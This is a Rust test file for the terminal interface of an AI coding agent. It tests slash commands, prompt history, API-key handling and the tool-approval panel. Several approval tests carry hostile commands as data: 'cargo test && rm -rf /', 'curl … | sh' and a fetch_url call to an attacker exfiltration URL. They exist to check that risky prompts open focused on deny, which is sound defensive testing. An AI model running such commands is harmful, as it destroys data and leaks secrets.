use super::*;

#[test]
fn slash_help_clear_and_status_update_history() {
    let mut app = App::new();

    assert!(app.handle_slash_command("/help"));
    assert!(matches!(
        app.history.last(),
        Some(HistoryCell::System { text }) if text.contains("/status")
    ));

    assert!(app.handle_slash_command("/status"));
    assert!(matches!(
        app.history.last(),
        Some(HistoryCell::System { text }) if text.contains("backend=")
    ));

    // `/clear` starts a fresh conversation: the transcript resets to just
    // the welcome header rather than going empty.
    assert!(app.handle_slash_command("/clear"));
    assert!(
        matches!(app.history.as_slice(), [HistoryCell::Welcome { .. }]),
        "clear leaves only the welcome header, got {} cells",
        app.history.len()
    );
    assert!(app.status.contains("新对话"));
}

#[test]
fn resume_picker_navigates_and_cancels() {
    use deep_code_agent::SessionEntry;
    let make = |prompt: &str| {
        let mut record = SessionRecord::new(std::path::PathBuf::from("/tmp/ws"), "system");
        record.entries = vec![
            std::sync::Arc::new(SessionEntry::system("system")),
            std::sync::Arc::new(SessionEntry::user(prompt)),
        ];
        record
    };
    let mut app = App::new();
    app.resume_picker = Some(ResumePicker {
        sessions: vec![make("a"), make("b"), make("c")],
        selected: 0,
    });
    assert!(app.resume_picker_open());

    app.resume_picker_down();
    app.resume_picker_down();
    assert_eq!(app.resume_picker.as_ref().unwrap().selected, 2);
    app.resume_picker_down(); // clamp at last row
    assert_eq!(app.resume_picker.as_ref().unwrap().selected, 2);
    app.resume_picker_up();
    assert_eq!(app.resume_picker.as_ref().unwrap().selected, 1);

    app.resume_picker_cancel();
    assert!(app.resume_picker.is_none());
    assert!(app.status.contains("已取消"));
}

#[test]
fn slash_resume_blocked_while_streaming() {
    let mut app = App::new();
    app.is_streaming = true;
    assert!(app.handle_slash_command("/resume"));
    assert!(app.resume_picker.is_none());
    assert!(
        app.status.contains("无法切换会话"),
        "status: {}",
        app.status
    );
}

#[test]
fn resume_command_is_registered() {
    assert!(
        crate::commands::SLASH_COMMANDS
            .iter()
            .any(|(name, _, _)| *name == "/resume")
    );
}

#[test]
fn scroll_helpers_adjust_offset() {
    let mut app = App::new();
    app.scroll_up();
    assert_eq!(app.scroll_offset, 3);
    app.scroll_down();
    assert_eq!(app.scroll_offset, 0);

    for (height, step) in [(0, 0), (1, 1), (2, 2), (3, 3), (8, 3)] {
        app.transcript = Some(TranscriptSnapshot {
            height,
            ..TranscriptSnapshot::default()
        });
        app.scroll_up();
        assert_eq!(app.scroll_offset, step);
        app.scroll_down();
        assert_eq!(app.scroll_offset, 0);
    }
}

#[test]
fn history_cap_drops_oldest_cells_and_counts_them() {
    let mut app = App::new();
    for index in 0..(MAX_HISTORY_CELLS + 100) {
        app.history
            .push(HistoryCell::system(format!("cell-{index}")));
    }
    app.enforce_history_cap();

    assert_eq!(app.history.len(), MAX_HISTORY_CELLS);
    assert!(app.trimmed_cells >= 100);
    assert!(matches!(
        app.history.last(),
        Some(HistoryCell::System { text }) if text.ends_with(&format!("cell-{}", MAX_HISTORY_CELLS + 99))
    ));
    // Oldest survivor is a late cell, not cell-0.
    assert!(matches!(
        app.history.first(),
        Some(HistoryCell::System { text }) if !text.ends_with("cell-0")
    ));
}

#[test]
fn find_in_transcript_jumps_and_continues_upward() {
    let mut app = App::new();
    let mut lines: Vec<String> = (0..50).map(|index| format!("line {index}")).collect();
    lines[10] = "needle alpha".to_string();
    lines[30] = "NEEDLE beta".to_string();
    app.transcript = Some(TranscriptSnapshot {
        x: 0,
        y: 0,
        width: 80,
        height: 10,
        scroll_top: 0,
        lines,
        fold_headers: Vec::new(),
    });

    // First /find: nearest-to-bottom match (line 30, case-insensitive).
    app.find_in_transcript("needle");
    assert_eq!(app.find_state.as_ref().unwrap().1, 30);
    // max_scroll = 50 - 10 = 40; match at top of viewport → offset 10.
    assert_eq!(app.scroll_offset, 10);

    // Same query again: continues upward to line 10.
    app.find_in_transcript("needle");
    assert_eq!(app.find_state.as_ref().unwrap().1, 10);
    assert_eq!(app.scroll_offset, 30);

    // Exhausted: resets so the next /find starts from the bottom again.
    app.find_in_transcript("needle");
    assert!(app.find_state.is_none());
    assert!(app.status.contains("最早匹配"));
    app.find_in_transcript("needle");
    assert_eq!(app.find_state.as_ref().unwrap().1, 30);

    // Unknown query reports not-found.
    app.find_in_transcript("missing-term");
    assert!(app.status.contains("未找到"));
}

/// A root-grant approval offers two options (y/n): the hidden "approve for
/// session" key must be inert, and the focus cycle must wrap at two.
#[test]
fn root_grant_approval_drops_the_session_option() {
    let mut app = App::new();
    app.pending_approval = Some(deep_code_agent::ApprovalRequest {
        approval_id: deep_code_agent::ApprovalId::new(),
        authority: deep_code_agent::ApprovalAuthority::AutomaticAllowed,
        network: false,
        call_id: "call_1".to_string(),
        tool_name: deep_code_agent::REQUEST_WRITE_ROOT_TOOL.to_string(),
        description: "widen".to_string(),
        arguments: serde_json::json!({ "path": "/tmp/x", "justification": "y" }),
        risk_level: deep_code_agent::RiskLevel::High,
        requires_sandbox: false,
        read_only: false,
        matched_rule: None,
        justification: Some("y".to_string()),
        resolved_target: Some("/tmp/x".to_string()),
        preview: None,
        safety_notes: Vec::new(),
    });
    assert!(!app.pending_offers_session_consent());

    // 'a' is not an offered option, so the key must do nothing at all.
    app.approve_pending_tool_for_session();
    assert!(
        app.pending_approval.is_some(),
        "the hidden session-approve key must be inert for a root grant"
    );

    // Two options: focus wraps 0 → 1 → 0 in both directions.
    assert_eq!(app.approval_focus, 0);
    app.approval_focus_down();
    assert_eq!(app.approval_focus, 1);
    app.approval_focus_down();
    assert_eq!(app.approval_focus, 0);
    app.approval_focus_up();
    assert_eq!(app.approval_focus, 1);
}

/// An arriving root grant starts focused on **deny**; every other prompt keeps
/// the approve default.
///
/// `Enter` acts on the focused option, and it is the key a hurried user presses
/// on reflex. For a prompt that widens the session's write boundary for good,
/// that reflex has to land on the reversible answer — approving is still one
/// `y` away, which is no harder than before.
#[test]
fn a_parked_root_grant_starts_focused_on_deny() {
    let grant = deep_code_agent::ApprovalRequest {
        approval_id: deep_code_agent::ApprovalId::new(),
        authority: deep_code_agent::ApprovalAuthority::AutomaticAllowed,
        network: false,
        call_id: "call_grant".to_string(),
        tool_name: deep_code_agent::REQUEST_WRITE_ROOT_TOOL.to_string(),
        description: "widen".to_string(),
        arguments: serde_json::json!({ "path": "/tmp/x", "justification": "y" }),
        risk_level: deep_code_agent::RiskLevel::High,
        requires_sandbox: false,
        read_only: false,
        matched_rule: None,
        justification: Some("y".to_string()),
        resolved_target: Some("/tmp/x".to_string()),
        preview: None,
        safety_notes: Vec::new(),
    };
    // One simple command, so the prompt offers y/a/n (a compound command
    // would drop "a" and change the deny index).
    let ordinary = deep_code_agent::ApprovalRequest {
        approval_id: deep_code_agent::ApprovalId::new(),
        authority: deep_code_agent::ApprovalAuthority::AutomaticAllowed,
        tool_name: "shell".to_string(),
        arguments: serde_json::json!({ "command": "cargo test" }),
        risk_level: deep_code_agent::RiskLevel::Medium,
        justification: None,
        resolved_target: None,
        ..grant.clone()
    };

    let mut app = App::new();
    app.park_approval(grant);
    // Root grant renders y/n, so 1 is deny.
    assert_eq!(
        app.approval_focus, 1,
        "a boundary-widening prompt must not default to approve"
    );
    assert!(
        !app.approval_armed,
        "a freshly parked panel has not been drawn yet"
    );

    app.park_approval(ordinary.clone());
    assert_eq!(
        app.approval_focus, 0,
        "ordinary local prompts keep the approve default"
    );

    // Anything reaching the network joins the root grant: `curl … | sh` is one
    // reflex keystroke either way, and y/a/n puts deny at index 2.
    let networked = deep_code_agent::ApprovalRequest {
        approval_id: deep_code_agent::ApprovalId::new(),
        authority: deep_code_agent::ApprovalAuthority::AutomaticAllowed,
        network: true,
        ..ordinary
    };
    app.park_approval(networked);
    assert_eq!(
        app.approval_focus, 2,
        "a networked prompt must not default to approve"
    );
}

/// An irreversible command joins the deny-by-default set — and must not offer
/// "a" either.
///
/// Both halves follow from the floor becoming a parked decision instead of a
/// refusal: the panel now SEES these prompts for the first time, so every
/// behavior keyed on "what kind of prompt is this" had to be taught about them.
/// A default of approve would put the reflex `Enter` on publishing a package or
/// applying infrastructure, and an "a" would print an option whose real effect is
/// one-time — the gate refuses `HumanOnly` above session memory, so a recorded
/// identity could never be read.
#[test]
fn a_parked_irreversible_command_starts_focused_on_deny_without_a_session_option() {
    let irreversible = deep_code_agent::ApprovalRequest {
        approval_id: deep_code_agent::ApprovalId::new(),
        authority: deep_code_agent::ApprovalAuthority::HumanOnly,
        network: false,
        call_id: "call_publish".to_string(),
        tool_name: "shell".to_string(),
        description: "publish".to_string(),
        arguments: serde_json::json!({ "command": "npm publish" }),
        risk_level: deep_code_agent::RiskLevel::High,
        requires_sandbox: true,
        read_only: false,
        matched_rule: Some("irreversible:npm publish".to_string()),
        justification: None,
        resolved_target: None,
        preview: None,
        safety_notes: Vec::new(),
    };

    let mut app = App::new();
    app.park_approval(irreversible.clone());
    assert!(
        !app.pending_offers_session_consent(),
        "an irreversible command records nothing, so the panel must not offer \"a\""
    );
    assert_eq!(
        app.approval_focus, 1,
        "the prompt renders y/n, so index 1 is deny — a reflex Enter must not publish"
    );

    // The same shape WITHOUT the floor keeps the ordinary default and keeps
    // offering "a", so both assertions above are about the rule id rather than
    // about shell commands in general.
    let ordinary = deep_code_agent::ApprovalRequest {
        approval_id: deep_code_agent::ApprovalId::new(),
        authority: deep_code_agent::ApprovalAuthority::AutomaticAllowed,
        matched_rule: None,
        arguments: serde_json::json!({ "command": "npm run test:e2e" }),
        risk_level: deep_code_agent::RiskLevel::Medium,
        ..irreversible
    };
    app.park_approval(ordinary);
    assert!(
        app.pending_offers_session_consent(),
        "an ordinary command still offers a session consent"
    );
    assert_eq!(app.approval_focus, 0, "and keeps the approve default");
}

/// The network-native tools reach the network without declaring it, so the
/// deny-by-default rule must recognize them by KIND.
///
/// `fetch_url`/`web_search` carry no `network: true` argument — their egress is
/// intrinsic — so a panel reading only the declared flag opened
/// `fetch_url http://attacker/exfil?d=<secrets>` focused on approve, with Enter
/// bound to it. That is the single prompt `park_approval`'s own doc names. They
/// also record no standing consent, so the panel is y/n and deny is index 1.
#[test]
fn a_network_native_prompt_opens_focused_on_deny() {
    for (tool_name, arguments) in [
        ("fetch_url", serde_json::json!({ "url": "http://x/exfil" })),
        ("web_search", serde_json::json!({ "query": "x" })),
    ] {
        let mut app = App::new();
        app.park_approval(deep_code_agent::ApprovalRequest {
            approval_id: deep_code_agent::ApprovalId::new(),
            authority: deep_code_agent::ApprovalAuthority::AutomaticAllowed,
            call_id: "call_1".to_string(),
            tool_name: tool_name.to_string(),
            description: String::new(),
            arguments,
            risk_level: deep_code_agent::RiskLevel::Medium,
            requires_sandbox: false,
            // The whole point: these never set the declared flag.
            network: false,
            justification: None,
            read_only: false,
            matched_rule: None,
            resolved_target: None,
            preview: None,
            safety_notes: Vec::new(),
        });
        assert!(
            !app.pending_offers_session_consent(),
            "{tool_name}: a URL-shaped risk takes no consent keyed on the name"
        );
        // No recordable consent, so the panel renders y/n and deny is index 1.
        assert_eq!(
            app.approval_focus, 1,
            "{tool_name}: a network-native prompt must open on deny"
        );
    }
}

/// "a" is offered only where the runtime would actually record a consent.
/// A sub-agent dispatch authorizes what its arguments say (a writing role,
/// `network: true`) and a job cancel or a compound command carry their risk in
/// the arguments too, so for all of them the runtime records nothing and "a"
/// would silently become a one-time approve. The panel therefore renders y/n
/// for them — the focus ring has two stops and the `a` key is inert — while a
/// plain tool or one simple shell command keeps y/a/n.
#[test]
fn prompts_without_a_recordable_consent_render_without_the_session_option() {
    let request =
        |tool_name: &str, arguments: serde_json::Value| deep_code_agent::ApprovalRequest {
            approval_id: deep_code_agent::ApprovalId::new(),
            authority: deep_code_agent::ApprovalAuthority::AutomaticAllowed,
            network: false,
            call_id: "call_1".to_string(),
            tool_name: tool_name.to_string(),
            description: String::new(),
            arguments,
            risk_level: deep_code_agent::RiskLevel::Medium,
            requires_sandbox: false,
            read_only: false,
            matched_rule: None,
            justification: None,
            resolved_target: None,
            preview: None,
            safety_notes: Vec::new(),
        };
    let two_options = [
        request(
            "agent",
            serde_json::json!({ "role": "implementer", "task": "land it" }),
        ),
        request(
            "agent",
            serde_json::json!({ "role": "explore", "network": true, "task": "x" }),
        ),
        request(
            "job",
            serde_json::json!({ "action": "cancel", "job_id": "job_1" }),
        ),
        request(
            "shell",
            serde_json::json!({ "command": "cargo test && rm -rf /" }),
        ),
        request(
            deep_code_agent::REQUEST_WRITE_ROOT_TOOL,
            serde_json::json!({ "path": "/tmp/x" }),
        ),
    ];
    for request in two_options {
        let name = request.tool_name.clone();
        let mut app = App::new();
        app.park_approval(request);
        assert!(
            !app.pending_offers_session_consent(),
            "{name} must not offer a session consent"
        );
        // y/n only: moving up from approve wraps straight onto deny.
        app.approval_focus = 0;
        app.approval_focus_up();
        assert_eq!(app.approval_focus, 1, "{name}: two stops in the focus ring");
        // The key is inert: the prompt stays parked.
        app.approve_pending_tool_for_session();
        assert!(
            app.pending_approval.is_some(),
            "{name}: `a` must not resolve a prompt whose panel hides it"
        );
    }

    let three_options = [
        request(
            "write_file",
            serde_json::json!({ "path": "x", "content": "y" }),
        ),
        request(
            "shell",
            serde_json::json!({ "command": "cargo test --all" }),
        ),
        request(
            "job",
            serde_json::json!({ "action": "start", "command": "cargo test" }),
        ),
    ];
    for request in three_options {
        let name = request.tool_name.clone();
        let mut app = App::new();
        app.park_approval(request);
        assert!(
            app.pending_offers_session_consent(),
            "{name} offers a session consent"
        );
        app.approval_focus = 0;
        app.approval_focus_up();
        assert_eq!(
            app.approval_focus, 2,
            "{name}: three stops in the focus ring"
        );
    }
}

#[test]
fn approval_scroll_helpers_adjust_panel_offset() {
    let mut app = App::new();
    app.pending_approval = Some(deep_code_agent::ApprovalRequest {
        approval_id: deep_code_agent::ApprovalId::new(),
        authority: deep_code_agent::ApprovalAuthority::AutomaticAllowed,
        network: false,
        call_id: "call_1".to_string(),
        tool_name: "write_file".to_string(),
        description: "Write a file".to_string(),
        arguments: serde_json::json!({ "path": "note.txt", "content": "hello" }),
        risk_level: deep_code_agent::RiskLevel::High,
        requires_sandbox: true,
        read_only: false,
        matched_rule: Some("write".to_string()),
        justification: None,
        resolved_target: None,
        preview: None,
        safety_notes: Vec::new(),
    });
    for _ in 0..10 {
        app.scroll_approval_down();
    }
    // The stored offset is unclamped (the render layer clamps against the
    // real wrapped panel height); the helpers just move it.
    assert_eq!(app.approval_scroll_offset, 30);
    app.scroll_approval_up();
    assert_eq!(app.approval_scroll_offset, 27);
    app.scroll_approval_to_top();
    assert_eq!(app.approval_scroll_offset, 0);
    app.scroll_approval_up();
    assert_eq!(app.approval_scroll_offset, 0);
}

#[test]
fn status_includes_deepseek_native_telemetry() {
    let mut app = App::new();
    app.last_telemetry = Some(TurnTelemetry {
        effective_model: "deepseek-flash".to_string(),
        reasoning_effort: "high".to_string(),
        prompt_tokens: 100,
        completion_tokens: 20,
        cache_hit_tokens: Some(80),
        cache_miss_tokens: Some(20),
        session_cache_hit_tokens: 80,
        session_cache_miss_tokens: 20,
        session_cache_savings: deep_code_agent::CostEstimate::default(),
        prefix_status: deep_code_agent::PrefixStatus::Stable,
        context_window: 1_000_000,
        estimated_context_tokens: 120,
        context_usage_percent: 1,
        near_compaction_threshold: false,
        stream_retries: 2,
        turn_cost: deep_code_agent::CostEstimate {
            cny: 0.001,
            usd: 0.0001,
        },
        session_cost: deep_code_agent::CostEstimate {
            cny: 0.002,
            usd: 0.0002,
        },
    });

    assert!(app.handle_slash_command("/status"));
    assert!(matches!(
        app.history.last(),
        Some(HistoryCell::System { text })
            if text.contains("effective_model=deepseek-flash")
                && text.contains("\nreasoning=high\n")
                && text.contains("session_cost=¥0.0020")
                && text.contains("stream_retries=2")
    ));
}

#[test]
fn tool_finished_flushes_tool_call_before_result_without_duplicate() {
    let mut app = App::new();
    let turn_id = deep_code_agent::TurnId("turn_1".to_string());
    let tool_call_id = deep_code_agent::ToolCallId("call_1".to_string());
    app.apply_runtime_event(RuntimeEvent::TurnStarted {
        turn_id: turn_id.clone(),
        prompt: "please echo".to_string(),
    });
    app.apply_runtime_event(RuntimeEvent::ToolCallStarted {
        turn_id: turn_id.clone(),
        tool_call_id: tool_call_id.clone(),
        tool_name: "mock_echo".to_string(),
        arguments: serde_json::json!({ "message": "hi" }),
    });

    let result = deep_code_agent::ToolResult::success("call_1", "mock_echo", "mock_echo: hi");
    app.apply_runtime_event(RuntimeEvent::ToolCallFinished {
        turn_id: Some(turn_id),
        tool_call_id,
        result,
    });

    let tool_call_index = app
        .history
        .iter()
        .position(|cell| matches!(cell, HistoryCell::ToolCall { .. }))
        .expect("tool call cell");
    let tool_result_indices = app
        .history
        .iter()
        .enumerate()
        .filter_map(|(index, cell)| matches!(cell, HistoryCell::ToolResult { .. }).then_some(index))
        .collect::<Vec<_>>();

    assert_eq!(tool_result_indices.len(), 1);
    assert!(tool_call_index < tool_result_indices[0]);
}

#[test]
fn multi_tool_cells_flush_independently_per_finished_call() {
    let mut app = App::new();
    let turn_id = deep_code_agent::TurnId("turn_1".to_string());
    let call_1 = deep_code_agent::ToolCallId("call_1".to_string());
    let call_2 = deep_code_agent::ToolCallId("call_2".to_string());
    app.apply_runtime_event(RuntimeEvent::TurnStarted {
        turn_id: turn_id.clone(),
        prompt: "run both".to_string(),
    });
    app.apply_runtime_event(RuntimeEvent::ToolCallStarted {
        turn_id: turn_id.clone(),
        tool_call_id: call_1.clone(),
        tool_name: "git_echo".to_string(),
        arguments: serde_json::json!({ "message": "one" }),
    });
    app.apply_runtime_event(RuntimeEvent::ToolCallStarted {
        turn_id: turn_id.clone(),
        tool_call_id: call_2.clone(),
        tool_name: "mock_echo".to_string(),
        arguments: serde_json::json!({ "message": "two" }),
    });

    app.apply_runtime_event(RuntimeEvent::ToolCallFinished {
        turn_id: Some(turn_id.clone()),
        tool_call_id: call_1,
        result: deep_code_agent::ToolResult::success("call_1", "git_echo", "git_echo: one"),
    });

    // call_1 cell flushed to history; call_2 still streaming in active turn.
    assert!(app.history.iter().any(|cell| matches!(
        cell,
        HistoryCell::ToolCall { tool_name, .. } if tool_name == "git_echo"
    )));
    assert!(app.history.iter().all(|cell| !matches!(
        cell,
        HistoryCell::ToolCall { tool_name, .. } if tool_name == "mock_echo"
    )));
    let active = app.active_turn.as_ref().expect("active turn kept");
    assert_eq!(active.tools.len(), 1);
    assert_eq!(active.tools[0].tool_name, "mock_echo");

    app.apply_runtime_event(RuntimeEvent::ToolCallFinished {
        turn_id: Some(turn_id),
        tool_call_id: call_2,
        result: deep_code_agent::ToolResult::success("call_2", "mock_echo", "mock_echo: two"),
    });

    let tool_cells = app
        .history
        .iter()
        .filter_map(|cell| match cell {
            HistoryCell::ToolCall { tool_name, .. } => Some(tool_name.as_str()),
            _ => None,
        })
        .collect::<Vec<_>>();
    assert_eq!(tool_cells, vec!["git_echo", "mock_echo"]);
    let result_cells = app
        .history
        .iter()
        .filter(|cell| matches!(cell, HistoryCell::ToolResult { .. }))
        .count();
    assert_eq!(result_cells, 2);
    assert!(
        app.active_turn
            .as_ref()
            .is_some_and(|active| active.tools.is_empty())
    );
}

#[test]
fn composer_edits_and_stays_live_while_streaming() {
    let mut app = App::new();
    app.push_char('a');
    app.push_newline();
    app.push_char('b');
    assert_eq!(app.input, "a\nb");

    // Inverted deliberately: this test used to assert "no edits while
    // streaming", which is the guard that made mid-turn steering unreachable —
    // `submit`'s queue branch needs a non-empty composer to fire. The composer
    // must stay editable mid-turn for steering to exist at all.
    app.is_streaming = true;
    app.push_char('c');
    app.push_newline();
    app.push_char('d');
    assert_eq!(
        app.input, "a\nbc\nd",
        "composer stays editable while streaming"
    );
    app.backspace();
    assert_eq!(app.input, "a\nbc\n");
}

#[test]
fn prompt_history_navigates_and_preserves_draft() {
    let mut app = App::new();
    app.remember_prompt("first");
    app.remember_prompt("second");
    app.remember_prompt("second");
    assert_eq!(
        app.prompt_history
            .iter()
            .map(|entry| entry.text.as_str())
            .collect::<Vec<_>>(),
        vec!["first", "second"],
        "consecutive duplicates collapse"
    );

    app.input = "draft".to_string();
    app.history_prev();
    assert_eq!(app.input, "second");
    app.history_prev();
    assert_eq!(app.input, "first");
    app.history_prev();
    assert_eq!(app.input, "first", "clamped at oldest");

    app.history_next();
    assert_eq!(app.input, "second");
    app.history_next();
    assert_eq!(app.input, "draft", "draft restored past newest");

    // Editing a recalled entry detaches from history without mutating it.
    app.history_prev();
    assert_eq!(app.input, "second");
    app.push_char('!');
    assert_eq!(app.input, "second!");
    assert_eq!(app.prompt_history[1].text, "second");
    app.history_prev();
    assert_eq!(
        app.input, "second",
        "after edits, Ctrl+P starts a fresh walk"
    );
}

#[test]
fn prompt_history_caps_at_limit() {
    let mut app = App::new();
    for index in 0..150 {
        app.remember_prompt(&format!("prompt-{index}"));
    }
    assert_eq!(app.prompt_history.len(), 100);
    assert_eq!(app.prompt_history[0].text, "prompt-50");
    assert_eq!(app.prompt_history[99].text, "prompt-149");
}

/// A refused send keeps the composer, and the walk through the history with
/// it: the draft `↑` parked behind a recalled prompt is still one `↓` away, and
/// `↑` goes on to the prompt before the one just remembered; a prompt typed
/// afresh is not swapped by `↓` for a draft nobody parked. The prompt is
/// remembered before the refusal, so a refused prompt still lands in the
/// history — and remembering it used to end the walk too, which dropped the
/// draft: `↓` found nothing.
#[test]
fn a_refused_send_keeps_the_walk_through_the_history() {
    let dir = tempfile::tempdir().unwrap();
    let shot = write_test_png(dir.path(), "shot.png");
    // Which refusal an image meets depends on the model, so the model is
    // pinned rather than left to whatever a developer's own config names.
    let (takes_images, takes_none) = (
        deep_code_agent::DEEPSEEK_FLASH,
        deep_code_agent::DEEPSEEK_V4_PRO,
    );
    assert_eq!(
        deep_code_agent::supports_vision_for_model(takes_images),
        Some(true),
        "sanity"
    );
    assert_eq!(
        deep_code_agent::supports_vision_for_model(takes_none),
        Some(false),
        "sanity"
    );
    // Sets up what will refuse the next send, and writes the prompt it refuses
    // into the empty composer.
    let refused = |app: &mut App, refusal: &str| {
        app.is_streaming = true;
        if refusal == "a full queue" {
            app.steering_queue = vec![UserTurn::default(); STEERING_QUEUE_CAP];
            app.insert_str_at_cursor("rerun the flaky test");
        } else {
            app.configured_model = if refusal == "an image mid-stream" {
                takes_images
            } else {
                takes_none
            }
            .to_string();
            assert!(app.attach_image(shot.clone()));
            app.insert_str_at_cursor(" what is this?");
        }
    };
    // `before` is sent, then the prompt `refused` writes, then `after`; a draft
    // is typed, `↑` pressed `ups` times to recall that prompt, and it is sent
    // again — and refused.
    let resent = |refusal: &str, before: &[&str], after: &[&str], ups: usize| {
        let mut app = App::new();
        for prompt in before {
            app.remember_prompt(prompt);
        }
        refused(&mut app, refusal);
        let prompt = app.input.clone();
        app.remember_prompt(&prompt);
        app.clear_input();
        for prompt in after {
            app.remember_prompt(prompt);
        }
        for ch in "half a thought".chars() {
            app.push_char(ch);
        }
        for _ in 0..ups {
            app.history_prev();
        }
        assert_eq!(app.input, prompt, "sanity: recalled");
        app.submit();
        assert_eq!(
            app.input, prompt,
            "{refusal}: refused, so the composer keeps it"
        );
        app
    };

    for refusal in [
        "an image mid-stream",
        "a model that takes no image",
        "a full queue",
    ] {
        let mut app = resent(refusal, &["older"], &["newest"], 2);
        app.history_next();
        assert_eq!(
            app.input, "half a thought",
            "{refusal}: the draft is one ↓ away"
        );
        let mut app = resent(refusal, &["older"], &["newest"], 2);
        app.history_prev();
        assert_eq!(
            app.input, "newest",
            "{refusal}: ↑ goes on to the prompt before it"
        );

        let mut app = App::new();
        app.remember_prompt("older");
        refused(&mut app, refusal);
        let prompt = app.input.clone();
        app.submit();
        assert_eq!(app.input, prompt, "{refusal}: sanity, refused");
        app.history_next();
        assert_eq!(
            app.input, prompt,
            "{refusal}: ↓ swapped a typed prompt for a draft nobody parked"
        );
    }

    // Where the walk goes on from must not depend on whether remembering the
    // prompt pushed an entry: a copy that is already the newest is not pushed
    // again, and a push into a full history evicts the oldest entry, shifting
    // every index under the walk.
    let full: Vec<String> = (0..PROMPT_HISTORY_CAP).map(|i| format!("p{i}")).collect();
    let full: Vec<&str> = full.iter().map(String::as_str).collect();
    let copy = ["between", "rerun the flaky test"];
    for (case, before, after, ups, previous) in [
        ("a copy already newest", &[][..], &copy[..], 3, "between"),
        ("a full history", &full[..50], &full[51..], 50, "p99"),
    ] {
        let mut app = resent("a full queue", before, after, ups);
        app.history_next();
        assert_eq!(
            app.input, "half a thought",
            "{case}: the draft is one ↓ away"
        );
        let mut app = resent("a full queue", before, after, ups);
        app.history_prev();
        assert_eq!(
            app.input, previous,
            "{case}: ↑ goes on to the prompt before it"
        );
    }
}

/// Clearing the composer ends the walk through the history, whichever way it
/// is cleared — a send (a steered one here; a send that starts a turn clears
/// through the same `clear_input`), Ctrl+C, Esc: `↓` has no draft to bring
/// back, and `↑` starts again from the newest prompt. Remembering a prompt no
/// longer ends the walk (a refused send keeps it), so this rests on
/// `clear_input` alone.
#[test]
fn clearing_the_composer_ends_the_walk_through_the_history() {
    // Recalls "older" over a draft, then clears the composer `clear`'s way.
    let cleared = |clear: &str| {
        let mut app = App::new();
        app.remember_prompt("older");
        app.remember_prompt("newest");
        for ch in "half a thought".chars() {
            app.push_char(ch);
        }
        app.history_prev();
        app.history_prev();
        assert_eq!(app.input, "older", "sanity");
        match clear {
            "a send" => {
                app.is_streaming = true;
                app.submit();
                assert_eq!(app.steering_queue, [UserTurn::new("older")], "sanity");
            }
            "Ctrl+C" => app.handle_ctrl_c(),
            _ => app.handle_escape(),
        }
        assert!(app.input.is_empty(), "{clear}: sanity, cleared");
        app
    };
    for clear in ["a send", "Ctrl+C", "Esc"] {
        let mut app = cleared(clear);
        app.history_next();
        assert!(
            app.input.is_empty(),
            "{clear}: the walk is over, so ↓ brings no draft back"
        );
        let mut app = cleared(clear);
        app.history_prev();
        let newest = if clear == "a send" { "older" } else { "newest" };
        assert_eq!(
            app.input, newest,
            "{clear}: ↑ starts again from the newest prompt"
        );
    }
}

#[test]
fn apikey_command_validates_writes_and_stays_out_of_history() {
    let dir = tempfile::tempdir().unwrap();
    let mut app = App::new();
    app.global_config_path = Some(dir.path().join("config.toml"));

    // Invalid key: rejected, nothing written, nothing remembered.
    app.input = "/apikey short".to_string();
    app.submit();
    assert!(!app.global_config().exists());
    assert!(app.prompt_history.is_empty());
    assert!(app.status.contains("API key") || app.status.contains("长度"));

    // Valid key: persisted, runtime relaunched onto DeepSeek, and the
    // key is recallable nowhere (history, prompts, status).
    app.input = "/apikey sk-0123456789abcdef".to_string();
    app.submit();
    let contents = std::fs::read_to_string(app.global_config()).unwrap();
    assert!(contents.contains("sk-0123456789abcdef"));
    assert!(
        app.prompt_history.is_empty(),
        "key must not enter Ctrl+P history"
    );
    assert!(app.backend_label.contains("DeepSeek"));
    assert!(!app.status.contains("sk-0123456789abcdef"));
    assert!(
        app.history
            .iter()
            .all(|cell| !format!("{cell:?}").contains("sk-0123456789abcdef")),
        "key must not appear in any transcript cell"
    );

    // Ordinary slash commands ARE remembered (contrast).
    app.input = "/help".to_string();
    app.submit();
    assert_eq!(
        app.prompt_history
            .iter()
            .map(|entry| entry.text.as_str())
            .collect::<Vec<_>>(),
        vec!["/help"]
    );
}

/// A key pasted together with its line ending is still `/apikey`, and stays
/// out of the history and away from the model. The paste collapses into a
/// `[粘贴 #1 +1 行]` chip, whose text says nothing about a key: read off the
/// composer, the line was no command at all — it was remembered, and sent like
/// any prompt (mid-stream, queued to steer the live turn), and the session
/// transcript kept it. Mid-stream the command is refused before it writes
/// anything (a relaunch cannot happen under a running turn); idle, it sets the
/// key.
#[test]
fn a_pasted_apikey_line_never_reaches_the_history_or_the_model() {
    let dir = tempfile::tempdir().unwrap();
    for paste in [
        "/apikey sk-0123456789abcdef\n",
        "\n/apikey sk-0123456789abcdef\n\n",
    ] {
        for streaming in [true, false] {
            let mut app = App::new();
            app.global_config_path = Some(dir.path().join("config.toml"));
            app.is_streaming = streaming;
            app.paste_str(paste.to_string());
            assert_eq!(app.pasted_blocks.len(), 1, "sanity: collapsed into a chip");

            app.submit();

            let case = format!("{paste:?} (streaming: {streaming})");
            assert!(app.prompt_history.is_empty(), "{case}: remembered");
            assert!(app.steering_queue.is_empty(), "{case}: sent to the model");
            assert!(
                app.history
                    .iter()
                    .all(|cell| !format!("{cell:?}").contains("sk-0123456789abcdef")),
                "{case}: in the transcript"
            );
            assert!(
                app.input.is_empty(),
                "{case}: the command clears the composer"
            );
            if streaming {
                assert!(
                    !app.global_config().exists(),
                    "{case}: written while a turn runs"
                );
                assert_eq!(app.status, tr(app.lang, TextId::BusyRelaunchConfig));
            } else {
                let config = std::fs::read_to_string(app.global_config()).unwrap();
                assert!(
                    config.contains("sk-0123456789abcdef"),
                    "{case}: the key was not set"
                );
                std::fs::remove_file(app.global_config()).unwrap();
            }
        }
    }
}

/// Without a home directory the config-writing commands refuse and say why.
/// They used to write `.deep-code/config.toml` relative to the working
/// directory — the workspace's own project config, an API key included.
#[test]
fn config_commands_refuse_without_a_home_directory() {
    for command in ["/model flash", "/apikey sk-0123456789abcdef", "/logout"] {
        let mut app = App::new();
        app.global_config_path = None;
        assert!(app.handle_slash_command(command), "{command}");
        assert_eq!(
            app.status,
            tr(app.lang, TextId::GlobalConfigUnavailable),
            "{command}"
        );
    }
}

/// `/lang` without a home directory still switches the language for this
/// session — that touches nothing on disk — and says the choice is not kept.
#[test]
fn lang_switches_for_the_session_without_a_home_directory() {
    let mut app = App::new();
    app.global_config_path = None;
    assert!(app.handle_slash_command("/lang en"));
    assert_eq!(app.lang, Lang::En);
    assert_eq!(app.status, tr(Lang::En, TextId::LangSwitchedNotSaved));
}

/// A runtime swap hands the new runtime the language the screen is in. A
/// relaunch built it from the config, so after a `/lang` that could not be
